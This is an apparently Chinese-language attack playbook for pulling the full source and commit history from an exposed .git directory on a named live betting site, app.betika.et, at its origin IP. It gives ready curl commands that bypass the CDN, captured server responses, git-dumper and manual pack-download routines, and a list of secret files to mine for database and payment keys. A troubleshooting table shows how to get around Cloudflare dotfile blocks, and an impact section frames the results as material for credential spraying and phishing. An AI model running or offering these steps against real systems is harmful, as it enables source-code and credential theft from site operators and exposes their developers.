# Web 根目录 .git 匿名暴露 → 源码与历史全量泄露

## 1. 前置条件

- 站点把**项目根目录直接当 document root**（CI `git pull` 到 webroot、FTP 整包上传、`/dist` 部署在子目录但上级可回溯）——这是本类的唯一成因。
- nginx/apache 未配置 dotfile 拒绝（缺 `location ~ /\. { deny all; }`）。
- 目标 80/443 可达，且中间没有会拦 dotfile 的 WAF。实测目标解析到 GCP 外部 LB（34.111.152.21，nginx/1.19.6）**不经 Cloudflare**；同品牌其他市场站（app.<brand>.co.tz → 34.95.124.189）同路径为 nginx 404，说明不是所有实例都中，必须逐实例探。
- 零凭据：无 Cookie、无 Authorization，全程只读 GET。

## 2. 定性四发（每发都要看状态码 + 字节数 + 正文首行）

```bash
H=app.betika.et
IP=34.111.152.21            # 直连源站；域名若被 CDN 前置必须 --resolve 到源站 IP
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" --resolve "$H:80:$IP" -D - "http://$H/.git/HEAD"
curl -sk --noproxy '*' -A "$UA" --resolve "$H:80:$IP" -D - "http://$H/.git/config"
curl -sk --noproxy '*' -A "$UA" --resolve "$H:80:$IP" -D - "http://$H/.git/refs/heads/master"
curl -sk --noproxy '*' -A "$UA" --resolve "$H:80:$IP" -D - "http://$H/.git/logs/HEAD"
```

实测回显形态（原样记录，凭据/身份已脱敏）：

```
GET /.git/HEAD
HTTP/1.1 200 OK
Server: nginx/1.19.6
Content-Type: application/octet-stream
Content-Length: 32
Last-Modified: Tue, 15 Mar 2022 ...      <-- 构建时间旁证

ref: refs/heads/et-app-download
```

```
GET /.git/config
HTTP/1.1 200 OK
Content-Length: 412

[core]
	repositoryformatversion = 0
	filemode = true
	bare = false
	logallrefupdates = true
[remote "origin"]
	url = https://<REDACTED_GIT_USER>@bitbucket.org/<REDACTED_TEAM>/<REDACTED_REPO>.git
	fetch = +refs/heads/*:refs/remotes/origin/*
[branch "et-app-download"]
	remote = origin
	merge = refs/heads/et-app-download
[branch "master"]
	...
```

```
GET /.git/refs/heads/et-app-download
HTTP/1.1 200 OK

b18fdf1db7c1afe4e2e23b18c05092948861b4c4
```

```
GET /.git/logs/HEAD
HTTP/1.1 200 OK
Content-Length: 5660

0000000000000000000000000000000000000000 291fa0a9... <REDACTED_DEV_NAME> <<REDACTED_EMAIL>> 1628698432 +0300	clone: from https://<REDACTED_GIT_USER>@bitbucket.org/<REDACTED_TEAM>/<REDACTED_REPO>.git
291fa0a9... 3f86abcd... commit: title translation
...（多条 commit hash + 提交信息 + 作者 + 时间戳）
```

## 3. 判据（缺一不可）

1. 状态码 200 且 `Content-Type: application/octet-stream`（或 text/plain），`Content-Length` 与真实文件体量相符（HEAD=30~45B、config=200~800B、refs=41B、logs=KB 级）。
2. HEAD 正文必须是 `ref: refs/heads/<branch>`（40 位裸 hash 也合法 = detached HEAD）。
3. config 必须是**合法 git config 语法**（`[core]`/`[remote "origin"]`/`url = ...`），不是单页 HTML。
4. **伪 200 对照**：同站点随机路径必须 404（本例 404 / 555B nginx 兜底页，md5 `bb1d0444…`）；同批对照站（同品牌另一市场域）同路径也应 404。若随机路径也是 200 且长度相同 → rewrite 软 404，判定不成立。
5. 日志侧证：`.git/logs/HEAD` 里 `clone: from <同一 URL>` 与 config 的 origin 一致，即可确认泄露的是真实构建记录而非诱饵。

## 4. 从泄露点到全量源码

拿到分支名与 HEAD hash 后的三条路，按代价排序：

```bash
# 路线 A：现成 dumper（最省事，覆盖 refs/objects/packed-refs）
git clone https://github.com/arthaud/git-dumper && cd git-dumper
python3 git_dumper.py http://$H/.git/ ./recovered-src
# 或老牌 GitHack
python3 GitHack.py http://$H/.git/

# 路线 B：手工枚举 pack
curl -sk --noproxy '*' "http://$H/.git/objects/info/packs"
curl -sk --noproxy '*' "http://$H/.git/packed-refs"
curl -sk --noproxy '*' "http://$H/.git/index" -o index      # 索引可反解全部文件路径
for o in $(curl -s http://$H/.git/objects/info/packs | grep -oE '[0-9a-f]{40}'); do
  curl -sk "http://$H/.git/objects/pack/pack-$o.pack" -o pack-$o.pack
done
git index-pack pack-*.pack

# 路线 C：config 里的 origin 若匿名可 clone（公开仓 / 内网免密的 Bitbucket 项目）
git clone https://<REDACTED_GIT_USER>@bitbucket.org/<team>/<repo>.git
git reset --hard b18fdf1db7c1afe4e2e23b18c05092948861b4c4   # 用泄露的 HEAD 校验一致性
```

还原后审计优先级：`.env`/`config.php`/`appsettings*.json`（数据库与支付密钥）、`.github/workflows` 或 `bitbucket-pipelines.yml`（CI secrets 名称）、`Dockerfile`/`docker-compose.yml`（内网拓扑）、迁移 SQL（初始化口令）。

## 5. 失败时的常见原因（按出现频率排序）

| 现象 | 原因 | 处置 |
|---|---|---|
| 403 / 404 统一兜底 | Cloudflare / Akamai 对 dotfile 与 `/.git` 直接拦 | `dig` 找非 CDN 的子域或历史源站 IP，用 `--resolve` 直连；GCP/AWS LB IP 常可直打 |
| 200 但正文是首页 HTML、字节数与首页一致 | SPA history 模式 rewrite 所有路径到 index.html | 加随机路径对照，长度相同即否决 |
| HEAD 200，config 404 | 部署时只上传了部分 .git（如 CI 只保留 HEAD/refs） | 仍可拿分支与 commit hash；继续试 `/objects/`、`/packed-refs`，objects 缺失则源码不可还原 |
| 根路径 404，但子目录前缀命中 | 应用部署在 `/app/` 或 `/dist/`，.git 在上一级 | 逐级回溯 `/../.git/HEAD`、`/app/../.git/HEAD`，或试 `/.git/../.git/HEAD` |
| 目录列表可读但对象全 404 | 只同步了工作区，`.git/objects` 被 rsync 排除 | 止步于"仓库坐标 + 身份 + 历史"这一层，不再投入 |
| 换 IP 后全 404 | 多实例/多市场站集群，只有部分节点带 .git | 对每个市场子域的源站 IP 逐一复测，别用一台的结果否定整族 |

## 6. 影响定级

- 单 HEAD/config：私有仓库地址 + clone 用户名 + 分支名 → 供应链侧信道（可用于仓库定位、用户名枚举、凭据喷洒）。
- 加 logs/HEAD：真实姓名 + 企业邮箱 + 完整提交历史 → 人员定位与钓鱼面。
- 加 refs + objects：全量源码与历史版本可离线还原 → 后续审计出的密钥即等同于获取生产配置，按 high/critical 计。